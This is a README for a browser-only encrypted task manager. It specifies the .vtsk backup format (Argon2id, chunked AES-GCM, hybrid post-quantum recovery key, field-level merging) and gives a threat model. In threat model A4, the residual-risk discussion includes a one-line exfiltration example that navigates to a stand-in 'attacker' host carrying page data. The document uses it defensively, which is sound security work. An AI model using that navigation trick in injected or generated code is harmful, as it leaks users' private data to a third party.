<p align="center">
  <img src="public/favicon.svg" width="88" height="88" alt="vault-tasks" />
</p>

<p align="center">
  <img src="https://img.shields.io/badge/React-19-087EA4?style=flat&logo=react&logoColor=white" alt="React 19" />
  <img src="https://img.shields.io/badge/TypeScript-7-3178C6?style=flat&logo=typescript&logoColor=white" alt="TypeScript 7" />
  <img src="https://img.shields.io/badge/Vite-8-646CFF?style=flat&logo=vite&logoColor=white" alt="Vite 8" />
  <img src="https://img.shields.io/badge/Tailwind_CSS-4-06B6D4?style=flat&logo=tailwindcss&logoColor=white" alt="Tailwind CSS 4" />
  <img src="https://img.shields.io/badge/Zod-4-3E67B1?style=flat&logo=zod&logoColor=white" alt="Zod 4" />
  <img src="https://img.shields.io/badge/PWA-offline-5A0FC8?style=flat&logo=pwa&logoColor=white" alt="PWA" />
  <img src="https://img.shields.io/badge/Vitest-5-6E9F18?style=flat&logo=vitest&logoColor=white" alt="Vitest 5" />
  <img src="https://img.shields.io/badge/Playwright-1.65-2EAD33?style=flat" alt="Playwright 1.65" />
  <a href="LICENSE">
    <img src="https://img.shields.io/badge/License-MIT-8A8A8A?style=flat&logo=github&logoColor=white" />
  </a>
</p>

<p align="center">
  <a href="#scripts">Scripts</a> ·
  <a href="#tests">Tests</a> ·
  <a href="#vtsk-file-format">.vtsk format</a> ·
  <a href="#threat-model">Threat model</a>
</p>

A task manager that runs entirely in the browser, with no accounts and no server. It organizes work
into projects with subtasks, tags, priorities, due dates and file attachments, and shows it as a
list, a board or a calendar. It is available in English and Spanish, with light and dark themes,
and installs as a PWA for offline use.

Data never leaves the device. To back it up or move it to another computer, it is exported to an
encrypted `.vtsk` file that opens with the password chosen at export time or with a recovery key.
On import, the backup is merged field by field with the current data or replaces it, and the import
can be undone for 5 days.

The main technical decisions, detailed in [.vtsk format](#vtsk-file-format) and
[Threat model](#threat-model):

| Aspect      | How it is handled                                                      |
| ----------- | ---------------------------------------------------------------------- |
| Password    | Argon2id, 256 MiB, calibrated to about 2 s per attempt                 |
| Content     | AES-256-GCM in 64 KiB chunks (STREAM), PADMÉ padding                   |
| Recovery    | Hybrid P-384 + ML-KEM-1024 key                                         |
| Integrity   | HMAC-SHA-256 over the header and a full check after writing            |
| Merge       | Last writer wins per field, with a hybrid logical clock                |
| Web surface | Strict CSP, Trusted Types and a Web Worker for Argon2id and encryption |

## Scripts

| Script                 | What it does                                          |
| ---------------------- | ----------------------------------------------------- |
| `npm run dev`          | Development server (no CSP: Vite uses inline scripts) |
| `npm run build`        | Type check and production build into `dist/`          |
| `npm run preview`      | Serves the production build, with CSP                 |
| `npm run lint`         | oxlint with type-aware rules                          |
| `npm run format`       | Prettier                                              |
| `npm run format:check` | Checks formatting without changing files              |
| `npm run typecheck`    | TypeScript                                            |
| `npm test`             | Unit and hook tests (Vitest)                          |
| `npm run test:watch`   | Vitest in watch mode                                  |
| `npm run test:e2e`     | End-to-end tests against the build (Playwright)       |

Before running the e2e tests, install the browsers once: `npx playwright install chromium webkit`.

To add shadcn/ui components: `npx shadcn@latest add <component>`.

## Tests

- **Unit** (`src/**/*.test.ts` and `config/**/*.test.ts`): run in Node with `fake-indexeddb`.
  They cover the database, the encrypted format (with fixed v1 and v2 vectors in
  `vtsk/vector.test.ts`), backup merging, view logic and the CSP directives
  (`config/csp.test.ts`).
- **React hooks**: files that start with `// @vitest-environment happy-dom` use
  `@testing-library/react`. This is the case for the export, import and recovery key renewal flows
  (`src/features/backup/ui/use-*-flow.test.ts`).
- **End-to-end** (`e2e/`): Playwright with Chromium and WebKit against the production build, CSP
  included.

## `.vtsk` file format

Specification of vault-tasks encrypted backups. It describes what the code in
`src/features/backup/vtsk/` and `src/features/backup/data/payload.ts` does. If the code and this
section disagree, one of them has a bug.

- **Current write version:** 2. The app only writes v2.
- **Read versions:** 1 and 2.
- **MIME type:** `application/x-vtsk`, extension `.vtsk`.
- **Test vectors:** `src/features/backup/vtsk/vector.test.ts` (one v1 file and one v2 file, with
  their password and recovery code). Any change that breaks them breaks compatibility.

### Notation

| Symbol                     | Meaning                                                                     |
| -------------------------- | --------------------------------------------------------------------------- |
| `‖`                        | Byte concatenation                                                          |
| `u8`, `u32`, `u64`         | Unsigned integers, **big-endian**                                           |
| `utf8(s)`                  | UTF-8 encoding of string `s`                                                |
| `b64(x)`                   | Standard Base64 (RFC 4648 §4) with `=` padding                              |
| `random(n)`                | `n` bytes from `crypto.getRandomValues`                                     |
| `HKDF(ikm, salt, info, n)` | HKDF-SHA-256 (RFC 5869) with `n` output bytes; empty `salt` = 0-byte string |
| `GCM(k, iv, aad, p)`       | AES-256-GCM, 16-byte tag appended to the ciphertext                         |
| `L(x)`                     | Domain label `utf8("vtsk/v{version}/" ‖ x)`, for example `vtsk/v2/payload`  |

Labels in use: `header`, `payload`, `recovery`, `wrap/password`, `wrap/recovery`. Each version has
its own, so a key derived for v1 never matches one derived for v2.

### File layout

```
offset  size     field
0       4        magic = "VTSK" (56 54 53 4B)
4       1        version (u8): 1 or 2
5       4        H = JSON header length (u32), 1 ≤ H ≤ 65 536
9       H        JSON header in UTF-8
9+H     32       header MAC
41+H    …        encrypted body (to the end of the file)
```

The first 9 bytes are the **prefix**. `signed = prefix ‖ JSON header`.

When reading:

1. If the magic does not match → `not-vtsk`. If the version is neither 1 nor 2 → `unsupported`.
2. If `H = 0`, `H > 65 536` or the file is shorter than `9 + H + 32` → `corrupt`.
3. The header is validated with a zod schema (fixed types, lengths and ranges) chosen by the version
   byte; the `v` field in the JSON must equal that byte. If it does not validate → `corrupt`.
4. The MAC **cannot** be checked yet: its key comes from the DEK. It is checked right after the DEK
   is unwrapped (see [Unlocking](#unlocking)). Until then the header is untrusted and is only used
   to attempt unlocking.

### v2 header

```json
{
  "v": 2,
  "chunk": 65536,
  "salt": "<b64 of 32 bytes>",
  "keys": [ <slot>, ... ]
}
```

| Field   | Rule                                                                           |
| ------- | ------------------------------------------------------------------------------ |
| `chunk` | Plaintext chunk size. Only 65 536 is accepted; any other value → `unsupported` |
| `salt`  | 32-byte salt for deriving the body key. Random per file                        |
| `keys`  | Between 1 and 8 slots. Every slot wraps the same DEK                           |

Schema limits: base64 strings of up to 512 characters (4 096 for `kem`) and integers between 1 and
16 777 216.

#### Password slot

```json
{ "kind": "password", "salt": "<b64 16 bytes>", "m": 262144, "t": 3, "p": 1, "wrap": "<b64 48 bytes>" }
```

```
KEK_pw = Argon2id(password = utf8(NFC(password)), salt, m KiB, t iterations, p lanes, 32 bytes)
wrap   = GCM(KEK_pw, iv = 0¹², aad = L("wrap/password"), DEK)
```

`KEK_pw` is used directly as the AES key (no intermediate HKDF).

**Parameters the app writes:** `m = 262 144` (256 MiB), `p = 1` and
`t = clamp(⌈2000 ms / duration of one pass with t = 1⌉, 3, 12)`. In other words, it is calibrated
on the device to take about 2 s, with at least 3 iterations.

**Parameters accepted when reading:** `8·p ≤ m ≤ 1 048 576`, `1 ≤ t ≤ 64`, `1 ≤ p ≤ 4`. Outside
that range → `unsupported`. The ceiling exists so that a tampered file cannot ask for more than
1 GiB of memory. The write floor is **not** enforced when reading: weak parameters only weaken a
file that its own author chose to make weak.

#### Recovery slot (v2, hybrid classical + post-quantum)

```json
{ "kind": "recovery", "epk": "<b64 97 bytes>", "kem": "<b64 1568 bytes>", "wrap": "<b64 48 bytes>" }
```

**Seed and code.** The recovery key is a seed `seed = random(32)`. It is shown to the user as a
code:

```
code = Crockford-Base32(seed ‖ SHA-256(seed)[0..3])     → 35 bytes = 56 characters
       grouped in fours with "-"                         → 14 groups
```

The alphabet is `0123456789ABCDEFGHJKMNPQRSTVWXYZ`. When reading, the code is uppercased, spaces
and hyphens are removed, `O → 0` and `I`, `L → 1`. The 3 check bytes only catch typos: they add no
security.

**Keys derived from the seed.**

```
ec_seed  = HKDF(seed, salt = ∅, info = "vtsk/v2/recovery/p384",        72 bytes)
kem_seed = HKDF(seed, salt = ∅, info = "vtsk/v2/recovery/ml-kem-1024", 64 bytes)
sk_ec    = mapHashToField(ec_seed, n_P384)      (@noble/curves: (ec_seed mod (n−1)) + 1)
pk_ec    = sk_ec · G, uncompressed P-384 point (97 bytes)
(pk_kem, sk_kem) = ML-KEM-1024.KeyGen(d = kem_seed[0..32], z = kem_seed[32..64])   (FIPS 203)
```

The 192 extra bits of `ec_seed` over the curve order keep the modular reduction bias around
2⁻¹⁹², which is negligible.

The app only stores `pk_ec`, `pk_kem`, the creation date and an identifier
`id = hex(SHA-256(pk_ec ‖ pk_kem)[0..8])` in IndexedDB. The seed is never stored. The identifier
is **not** written to v2 files, so two backups made with the same recovery key cannot be linked
through their headers.

**Encapsulation (when writing).**

```
(esk, epk) = ephemeral P-384 key pair;  epk uncompressed, 97 bytes
ss_ec      = x coordinate of ECDH(esk, pk_ec)                 (48 bytes)
(kem, ss_kem) = ML-KEM-1024.Encaps(pk_kem)                    (kem: 1568 bytes, ss_kem: 32 bytes)
KEK_rec    = HKDF(ikm  = ss_ec ‖ ss_kem,
                  salt = SHA-256(epk ‖ kem ‖ pk_ec ‖ pk_kem),
                  info = L("recovery"), 32 bytes)
wrap       = GCM(KEK_rec, iv = 0¹², aad = L("wrap/recovery"), DEK)
```

The combiner puts both shared secrets in the IKM and the full transcript in the salt: as long as
one of the two schemes (P-384 or ML-KEM-1024) remains secure, so does `KEK_rec`.

**Decapsulation.** `sk_ec` and `sk_kem` are re-derived from the seed and `KEK_rec` is recomputed
with `ss_kem = ML-KEM-1024.Decaps(kem, sk_kem)`.

#### Why the zero IV is correct for key wrapping

Both `wrap` values use AES-GCM with an all-zero 12-byte IV. This is safe because each `KEK`
encrypts a single message in its lifetime: `KEK_pw` depends on a fresh random 16-byte salt in every
file and `KEK_rec` on a fresh ephemeral key pair. If a slot ever reused a KEK for two messages, this
scheme would no longer be secure.

### Body

#### Body key

```
DEK       = random(32)                                  (one per file)
K_payload = HKDF(DEK, salt = header.salt, info = L("payload"), 32 bytes)  → AES-256-GCM
K_mac     = HKDF(DEK, salt = ∅,           info = L("header"),  32 bytes)  → HMAC-SHA-256
MAC       = HMAC-SHA-256(K_mac, signed)
```

#### Plaintext before encryption (v2)

```
Z      = gzip(payload)                       (CompressionStream "gzip")
framed = u64(|Z|) ‖ Z ‖ 0^pad
|framed| = PADMÉ(8 + |Z|)
```

`PADMÉ(n)` (Nikitin et al., PETS 2019): if `n < 2`, `n`. Otherwise, with `E = ⌊log₂ n⌋` and
`S = ⌊log₂ E⌋ + 1`, `n` is rounded up to a multiple of `2^(E−S)`. Padding costs at most 11.1 % and
limits what the file size reveals about the content to `O(log log n)` bits.

#### Chunked encryption (STREAM)

`framed` is split into 65 536-byte chunks. All of them are exactly 65 536 bytes except the last,
which has between 1 and 65 536. There is never an empty final chunk: if `framed` is an exact
multiple, the last full chunk is the final one.

```
nonce_i = 0³ ‖ u64(i) ‖ u8(last ? 1 : 0)            (12 bytes)
C_i     = GCM(K_payload, nonce_i, aad = ∅, chunk_i)   (chunk_i ‖ 16-byte tag)
body    = C_0 ‖ C_1 ‖ … ‖ C_last
```

This is the STREAM construction by Hoang, Reyhanitabar, Rogaway and Vizár (2015). The counter
prevents reordering or duplicating chunks, and the last-chunk flag prevents truncating the file at
a chunk boundary: the chunk that would become the final one was encrypted with the flag at 0, so its
tag does not verify.

Total size: `9 + H + 32 + |framed| + 16 · ⌈|framed| / 65 536⌉`
(`src/features/backup/vtsk/sealed-size.ts`).

#### Decryption

1. Decrypt chunk by chunk; any invalid tag, or a final remainder shorter than 16 bytes →
   `corrupt`.
2. Remove the frame: read the `u64` length; every padding byte must be 0 and the total must be
   exactly `PADMÉ(8 + length)`. Otherwise → `corrupt`.
3. Decompress gzip, stopping with `too-large` if the output exceeds 2 GiB (protection against
   compression bombs).

### Unlocking

**With the password.** The first `password` slot is taken, `KEK_pw` is computed and the DEK is
unwrapped. If the GCM tag fails → `wrong-secret`. The header MAC is then checked with the DEK; if
it fails → `corrupt`.

**With the recovery code.** If the code does not have 56 valid characters or the checksum does not
match → `wrong-secret` without touching the file. If it is valid, all `recovery` slots are tried in
parallel and the DEK from the first one whose `wrap` decrypts is kept. The MAC is then checked with
that DEK. If no slot opens or the MAC fails → `wrong-secret`.

Checking the MAC with the DEK binds the slots to the file: a slot copied from another backup (whose
password the attacker knows) unwraps a different DEK, and the MAC fails.

### Check after writing

After writing a file, the app opens it again (`verify.ts`):

1. It unwraps the DEK with the `KEK_pw` it kept while writing and checks that it is the same.
2. It checks the header MAC.
3. It decrypts the whole body and compares the SHA-256 of the plaintext with the one computed
   before encryption.

If anything fails, the export ends with `corrupt`. When the browser lets the user choose where to
save, the file is written straight to disk in chunks and is emptied if the check fails. With a
regular download, the file is only handed over after it has been checked. Either way, no backup
that cannot be opened is left on disk looking valid.

### Plaintext content (`payload`, format 1)

```
"VTDB" ‖ u32(M) ‖ JSON manifest (M bytes, M ≤ 512 MiB) ‖ attachment data
```

The manifest (`manifest-schema.ts`) is `{ format: 1, exportedAt, tasks, projects, attachments }`.
Each attachment declares `bytes`; the data is concatenated in the same order as the `attachments`
array, and the total must reach exactly the end of the payload (otherwise → `corrupt`). Deleted
attachments have `bytes = 0`.

### Version 1 (read only)

Same prefix, MAC and STREAM encryption, with these differences:

- Labels `vtsk/v1/…`.
- The header also has `created` (integer ≥ 0).
- **No frame or padding:** the body is simply `gzip(payload)`.
- Classical-only recovery slot `{ kind, id, epk, rpk, wrap }`: the 56-character code decodes to the
  P-256 private scalar `d`; `rpk` is the recipient public key and `epk` the ephemeral one (both
  uncompressed P-256, 65 bytes).
  `KEK_rec = HKDF(ECDH x, salt = epk ‖ rpk, info = "vtsk/v1/recovery")`.
- The slot `id` does allow linking backups made with the same key.

### Errors

| Code           | When                                                                  |
| -------------- | --------------------------------------------------------------------- |
| `not-vtsk`     | The magic is not `VTSK`                                               |
| `unsupported`  | Unknown version, `chunk ≠ 65 536` or Argon2id parameters out of range |
| `wrong-secret` | The password or code does not open any slot                           |
| `corrupt`      | Malformed header, invalid MAC, tampered or truncated chunk, bad frame |
| `too-large`    | The decompressed content exceeds 2 GiB                                |

### Merging on import

Importing with "Combine with my data" applies these rules (`src/features/backup/data/merge.ts` and `plan.ts`).
The tests that pin them down are in `merge.test.ts`, `merge-contract.test.ts` and `import.test.ts`.

1. **Per-field stamps.** Every editable field of a task or project carries a stamp `{ t, d }`: `t`
   is a hybrid logical clock in milliseconds (`src/db/clock.ts`) and `d` the device id. The stamp
   with the higher `t` wins; on a tie, the one with the higher `d` (lexicographic order); if they
   are identical, the local one is kept.
2. **Permanent deletion is absorbing.** A record with `deleted` (deleted from the trash or by
   emptying the trash) always wins over a live version, **regardless of stamps**. A later edit on
   another device does not bring it back. Between two permanent deletions, the local one is kept.
3. **The trash is not a permanent deletion.** `trashedAt` is just another stamped field: moving a
   task to the trash on one device and editing it on another keeps both (the task stays in the
   trash, with the edit). Restoring and trashing again are resolved by the most recent stamp.
4. **Subtasks.** If a subtask's parent ends up permanently deleted, so does the subtask. If the
   parent moved to another project, the subtask moves with it.
5. **Attachments.** They are immutable. An attachment missing locally is added if its task is still
   alive; a deletion in the backup deletes the local one; attachments of dead tasks are removed.
6. **Clock.** After an import, the local clock jumps past the highest stamp in the backup (capped
   at 24 h ahead of the current time), so the next local edit beats everything imported.

Known limitation: the clock is kept in `localStorage`, which is not atomic across tabs. Two tabs on
the same device can issue the same stamp. This does not affect merging between devices (`d`
differs); on the same device both tabs write to the same database and the last IndexedDB write
wins.

## Threat model

What vault-tasks protects, against whom, and what it does **not** protect. The file format is
described in the [previous section](#vtsk-file-format); this section reasons about it.

### Assets

| Asset                        | Where it lives                                  | Property that matters      |
| ---------------------------- | ----------------------------------------------- | -------------------------- |
| Tasks, projects, attachments | Browser IndexedDB, **unencrypted**              | Availability, integrity    |
| `.vtsk` backups              | Wherever the user keeps them (disk, cloud, USB) | Confidentiality, integrity |
| Backup password              | The user's memory; never stored                 | Confidentiality            |
| Recovery code                | The user's paper copy or password manager       | Confidentiality            |
| Recovery public key          | IndexedDB (`meta.recoveryKey`)                  | Integrity                  |
| App code                     | GitHub Pages and the service worker cache       | Integrity                  |

### Assumptions

- The browser, its WebCrypto implementation and the operating system are trustworthy.
- `crypto.getRandomValues` is a CSPRNG.
- AES-256-GCM, HMAC-SHA-256, HKDF-SHA-256, Argon2id, P-384 and ML-KEM-1024 behave as their
  specifications say. P-384 and ML-KEM-1024 come from `@noble/curves` and `@noble/post-quantum`;
  Argon2id and streaming SHA-256 from `hash-wasm`.
- The user picks a password the app accepts (at least 8 characters and a zxcvbn score ≥ 3) or the
  word passphrase the app suggests.

### Adversaries and defenses

#### A1. Obtains a `.vtsk` backup (compromised cloud, lost USB drive, forwarded email)

This is the main scenario and the one the format is designed for.

- **Confidentiality.** Reading the content requires the DEK, and the DEK requires the password or
  the recovery code.
  - Via the password: an offline attack against Argon2id with 256 MiB and about 2 s of computation
    per attempt on the device that wrote the backup. The memory cost per attempt is high, which
    penalizes GPUs and ASICs, but it does not save a weak password: the zxcvbn policy is the other
    half of the defense.
  - Via the recovery code: the seed has 256 bits of entropy. It cannot be brute-forced.
- **What the file does reveal:** that it is a vault-tasks backup, the version, the number and kind
  of slots (whether there is a recovery key), the Argon2id parameters and the size rounded with
  PADMÉ (at most `O(log log n)` bits about the real compressed size). v2 has no recovery key
  identifier, so two backups from the same user cannot be linked through their headers. v1 can.
- **Future quantum adversary** ("harvest now, decrypt later"): the v2 recovery slot is hybrid
  P-384 + ML-KEM-1024 and holds as long as either one holds. The password path is symmetric
  (Argon2id + AES-256), and Grover only halves its bits. v1 recovery slots (P-256 only) do **not**
  resist a quantum adversary.

#### A2. Modifies a backup before it is imported

- **Body integrity.** Every 64 KiB chunk is authenticated with AES-GCM and a nonce with a counter
  and a last-chunk flag (STREAM). Reordering, duplicating or removing chunks, or truncating the
  file, is detected as `corrupt`.
- **Header integrity.** HMAC with a key derived from the DEK. It cannot be forged without the DEK.
  This also covers slot substitution: a slot copied from another backup (even if the attacker knows
  its password) unwraps a different DEK and the MAC fails.
- **Pre-authentication surface.** The header is parsed before the MAC can be checked. To limit that
  surface: 64 KiB maximum size, a zod schema with fixed types, maximum lengths on every string and
  no more than 8 slots.
- **Denial of service.** A tampered file can ask for expensive Argon2id parameters. The ceiling is
  1 GiB of memory and 64 iterations: it can stall for a while, but cannot bring the machine down.
  Argon2id, encryption and decryption run in a Web Worker, so the interface does not freeze.
  Decompression stops at 2 GiB (gzip bombs) and the manifest at 512 MiB.
- **Version downgrade.** A v2 backup cannot be turned into v1 without the DEK. Domain labels differ
  per version, so no key works for both.

#### A3. Hands the user a legitimate but malicious backup (one the user can open)

For example, someone shares their password and their backup. Encryption does not help here: the
user opens the backup on purpose.

- The manifest is validated with a zod schema before the database is touched.
- Before anything is applied, a review shows what is added, changed and deleted.
- The import is transactional (all or nothing) and a snapshot is kept so it can be undone for 5
  days.
- **Residual risk:** a backup with stamps in the future wins every merge. The local clock caps the
  jump it accepts at 24 h, but imported stamps stay as they came. Anyone importing a backup of
  doubtful origin should use "Replace my data" or review the preview carefully.

#### A4. Injects script into the page (XSS, compromised dependency in the browser)

If an attacker runs code on the app's origin, they see everything: IndexedDB is not encrypted and
the password passes through the page's memory. The defenses aim to prevent that execution and, if
it happens, to make exfiltration hard:

- **CSP** in the build: `script-src 'self' 'wasm-unsafe-eval'`, `connect-src 'none'`,
  `object-src 'none'`, `base-uri 'none'`, `form-action 'none'`. With `connect-src 'none'` there is
  no `fetch`, XHR, WebSocket or beacon to anywhere.
- **Trusted Types** required for scripts, with three named policies: the service worker one, the
  crypto worker one (each accepts a single URL) and a `default` policy that only allows one
  specific Radix CSS rule.
- End-to-end tests (`e2e/security.spec.ts`) that check the CSP on the real build.
- **Residual risk:** the CSP does not control top-level navigation. An injected script could
  exfiltrate data with `location = "https://attacker/?d=…"`. `style-src 'unsafe-inline'` is also
  allowed (the component library requires it).

#### A5. Has access to the unlocked device, or local malware

**Out of scope.** Data sits in clear text in the browser profile's IndexedDB. Anyone who can read
that profile can read the tasks. That is what operating system disk encryption is for, not the app.

One specific case to keep in mind: whoever can write to IndexedDB can replace the stored recovery
public key with their own. From then on, new backups would carry a slot the attacker can open. The
app does not detect this or show the key identifier, so the user has no way to check it. The fix is
to renew the recovery key from a trusted device.

#### A6. Controls the app's distribution (GitHub account, Pages, supply chain)

**Main residual risk.** Whoever can publish to GitHub Pages can serve a version that sends the
password out; the CSP is written by the build itself. Partial mitigations:

- Actions are pinned by SHA, with `persist-credentials: false` and minimal permissions; Dependabot
  checks npm and actions weekly; `package-lock.json` is in the repository.
- The service worker does not update on its own: it asks the user before switching versions.
- There is no way, outside the app itself, to verify that the served code matches a specific commit
  (there are no signed reproducible builds).
- `npm audit` flags vulnerabilities in `cross-spawn`, `glob` and `minimatch`. They come through
  `vite-plugin-pwa → workbox-build` and only run at build time, not in the served app.

### Memory and secrets in JavaScript

Clearing secrets from memory is a **best-effort** measure, not a guarantee. The code zeroes these
buffers with `fill(0)` as soon as it is done with them:

- The Argon2id output, when deriving the key from the password.
- The recovery seed, its derived keys and the P-384 and ML-KEM-1024 shared secrets.
- The DEK of a freshly exported backup, after it has been checked.

Some secrets stay in memory:

- **The DEK on import.** It is not zeroed after the backup is decrypted, nor when the MAC fails or
  the check stops halfway.
- **JavaScript strings.** The password and the recovery code are immutable and cannot be cleared.
  The password is also copied to the worker with `postMessage`, and the code stays in React state
  and on the page while it is shown.
- **Library copies.** hash-wasm leaves the password and the 256 MiB Argon2id working area in
  WebAssembly memory without clearing them. WebCrypto and `@noble` make their own internal copies.
- **`CryptoKey` objects.** They are not extractable, but they live as long as the engine decides.

With the password already in memory, an attacker who can read it (A4, A5) wins anyway.

### Decisions to revisit if something changes

| Decision                                     | Why it is correct today                            | What would invalidate it                               |
| -------------------------------------------- | -------------------------------------------------- | ------------------------------------------------------ |
| Zero IV in the AES-GCM key wrap              | Each KEK encrypts a single message                 | Reusing a KEK for two slots or two files               |
| Chunks without AAD                           | The DEK and the body salt are unique per file      | Reusing the DEK across files                           |
| Not enforcing the Argon2id floor on read     | It only weakens files their own author made weak   | Accepting third-party backups as the user's own        |
| Parsing the header before checking the MAC   | zod schema with fixed types and size limits        | A more permissive parser or unbounded fields           |
| Permanent deletion wins regardless of stamps | Avoids resurrecting data the user deleted for good | Wanting to undo a permanent deletion on another device |

### What is missing

- An external audit of the format and of the code in `src/features/backup/vtsk/`.
- Fuzzing of the header and payload parsers.
- A second, independent implementation that reads the vectors in `vector.test.ts`.
